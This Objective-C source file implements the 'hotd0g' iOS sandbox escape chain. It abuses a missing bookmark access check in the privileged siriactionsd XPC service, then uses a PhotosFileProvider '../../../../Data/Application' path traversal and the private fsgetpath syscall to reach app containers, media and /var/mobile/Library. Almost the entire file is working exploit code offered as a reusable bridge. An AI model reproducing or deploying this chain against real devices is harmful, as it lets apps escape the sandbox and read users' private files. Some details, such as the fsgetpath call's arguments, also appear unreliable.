//
//  Hotd0gBridge.m
//  l0wra1nCore
//
//  Objective-C implementation of the hotd0g sandbox escape chain.
//  Based on: https://github.com/lostfnm/hotd0g (GPL-3.0)
//  Vuln chain:
//  1. siriactionsd VCVoiceShortcutManagerAccessWrapper.resolveBookmarkData:completion:
//     Missing allowFileBookmarksAccess check → arbitrary bookmark resolution
//  2. PhotosFileProvider path traversal via ../../../../Data/Application
//     + fsgetpath LocalStorage inode → /private/var/mobile/Library
//

#import "Hotd0gBridge.h"
#import <Foundation/Foundation.h>
#import <XPC/XPC.h>
#import <sys/stat.h>
#import <fcntl.h>

// MARK: - XPC Protocol Definitions

@protocol VCVoiceShortcutManagerAccessWrapper
- (void)resolveBookmarkData:(NSData *)bookmarkData completion:(void (^)(NSData * _Nullable result, NSError * _Nullable error))completion;
@end

// MARK: - Implementation

@implementation Hotd0gBridgeObjC

// MARK: - Bookmark Creation

+ (NSData*)createBookmarkForPath:(NSString*)path error:(NSError**)error {
    NSURL *url = [NSURL fileURLWithPath:path];
    NSError *localError = nil;
    NSData *bookmark = [url bookmarkDataWithOptions:NSURLBookmarkCreationWithSecurityScope | NSURLBookmarkCreationSecurityScopeAllowOnlyReadAccess
                           includingResourceValuesForKeys:nil
                                    relativeToURL:nil
                                                error:&localError];
    if (error) *error = localError;
    return bookmark;
}

// MARK: - Stage 1: siriactionsd Bookmark Resolution

+ (BOOL)resolveBookmarkViaSiriactionsd:(NSData*)bookmarkData
                        completion:(void(^)(NSData* _Nullable result, NSError* _Nullable error))completion {

    // Connect to com.apple.siri.actionsd XPC service
    xpc_connection_t connection = xpc_connection_create_mach_service("com.apple.siri.actionsd",
                                                                     dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0),
                                                                     XPC_CONNECTION_MACH_SERVICE_PRIVILEGED);
    if (!connection) {
        NSError *err = [NSError errorWithDomain:@"Hotd0gBridge" code:1 userInfo:@{NSLocalizedDescriptionKey: @"Failed to create XPC connection to siriactionsd"}];
        completion(nil, err);
        return NO;
    }

    // Set up event handler
    xpc_connection_set_event_handler(connection, ^(xpc_object_t event) {
        if (event == XPC_ERROR_CONNECTION_INVALID || event == XPC_ERROR_TERMINATION_IMMINENT) {
            NSError *err = [NSError errorWithDomain:@"Hotd0gBridge" code:2 userInfo:@{NSLocalizedDescriptionKey: @"XPC connection invalidated"}];
            completion(nil, err);
            return;
        }
    });

    xpc_connection_resume(connection);

    // Create NSXPCConnection wrapper
    NSXPCConnection *xpcConn = [[NSXPCConnection alloc] initWithMachServiceName:@"com.apple.siri.actionsd"
                                                                       options:NSXPCConnectionPrivileged];
    xpcConn.exportedInterface = nil;
    xpcConn.remoteObjectInterface = [NSXPCInterface interfaceWithProtocol:@protocol(VCVoiceShortcutManagerAccessWrapper)];
    [xpcConn resume];

    // Get remote proxy and call resolveBookmarkData:completion:
    id<VCVoiceShortcutManagerAccessWrapper> proxy = [xpcConn remoteObjectProxyWithErrorHandler:^(NSError *error) {
        completion(nil, error);
    }];

    [proxy resolveBookmarkData:bookmarkData completion:^(NSData *result, NSError *error) {
        [xpcConn invalidate];
        xpc_connection_cancel(connection);
        completion(result, error);
    }];

    return YES;
}

// MARK: - Stage 2: PhotosFileProvider Traversal + fsgetpath

+ (BOOL)traversePhotosFileProviderWithBookmark:(NSData*)bookmarkData
                                containersRoot:(NSURL* _Nullable*)containersRoot
                                        mediaRoot:(NSURL* _Nullable*)mediaRoot
                                      libraryRoot:(NSURL* _Nullable*)libraryRoot
                                          error:(NSError**)error {

    // 1. Start bookmark resolution to get security-scoped URL
    NSError *localError = nil;
    NSURL *resolvedURL = nil;
    BOOL stale = NO;

    // Use the bookmark to get a security-scoped URL
    resolvedURL = [NSURL URLByResolvingBookmarkData:bookmarkData
                                            options:NSURLBookmarkResolutionWithSecurityScope
                                      relativeToURL:nil
                                bookmarkDataIsStale:&stale
                                             error:&localError];

    if (!resolvedURL) {
        if (error) *error = localError;
        return NO;
    }

    // 2. Start accessing the security-scoped resource
    if (![resolvedURL startAccessingSecurityScopedResource]) {
        if (error) *error = [NSError errorWithDomain:@"Hotd0gBridge" code:3 userInfo:@{NSLocalizedDescriptionKey: @"Failed to start accessing security-scoped resource"}];
        return NO;
    }

    // 3. Use NSFileCoordinator to access PhotosFileProvider
    NSFileCoordinator *coordinator = [[NSFileCoordinator alloc] init];
    __block BOOL success = NO;
    __block NSURL *foundContainers = nil;
    __block NSURL *foundMedia = nil;
    __block NSURL *foundLibrary = nil;

    [coordinator coordinateReadingItemAtURL:resolvedURL
                                    options:NSFileCoordinatorReadingWithoutChanges
                                      error:&localError
                                     byAccessor:^(NSURL *newURL) {
        // newURL points into PhotosFileProvider container
        // Now traverse: ../../../../Data/Application
        NSString *basePath = newURL.path;
        NSString *traversalPath = [basePath stringByAppendingPathComponent:@"../../../../Data/Application"];
        NSURL *containersURL = [NSURL fileURLWithPath:traversalPath];

        // Verify we can enumerate containers
        NSFileManager *fm = [NSFileManager defaultManager];
        NSArray *contents = [fm contentsOfDirectoryAtURL:containersURL
                                    includingPropertiesForKeys:@[NSURLLocalizedNameKey]
                                                       options:NSDirectoryEnumerationSkipsHiddenFiles
                                                         error:&localError];

        if (contents && contents.count > 0) {
            foundContainers = containersURL;
            foundMedia = [NSURL fileURLWithPath:@"/var/mobile/Media"];
            success = YES;
        }

        // 4. Use fsgetpath on LocalStorage inode to get /private/var/mobile/Library
        // LocalStorage is typically at /var/mobile/Library/LocalStorage
        // We need to find its inode and call fsgetpath
        int fd = open("/var/mobile/Library/LocalStorage", O_RDONLY | O_DIRECTORY);
        if (fd >= 0) {
            struct stat st;
            if (fstat(fd, &st) == 0) {
                // fsgetpath(2) - get path from file descriptor
                // This is a private syscall on iOS, but accessible via syscall(447, ...)
                char pathbuf[PATH_MAX];
                long result = syscall(447, fd, pathbuf, PATH_MAX); // SYS_fsgetpath
                if (result > 0) {
                    pathbuf[result] = '\0';
                    foundLibrary = [NSURL fileURLWithPath:pathbuf];
                }
            }
            close(fd);
        }

        // Fallback if fsgetpath fails
        if (!foundLibrary) {
            foundLibrary = [NSURL fileURLWithPath:@"/var/mobile/Library"];
        }
    }];

    [resolvedURL stopAccessingSecurityScopedResource];

    if (success) {
        if (containersRoot) *containersRoot = foundContainers;
        if (mediaRoot) *mediaRoot = foundMedia;
        if (libraryRoot) *libraryRoot = foundLibrary;
    } else {
        if (error) *error = localError ?: [NSError errorWithDomain:@"Hotd0gBridge" code:4 userInfo:@{NSLocalizedDescriptionKey: @"Failed to traverse PhotosFileProvider"}];
    }

    return success;
}

@end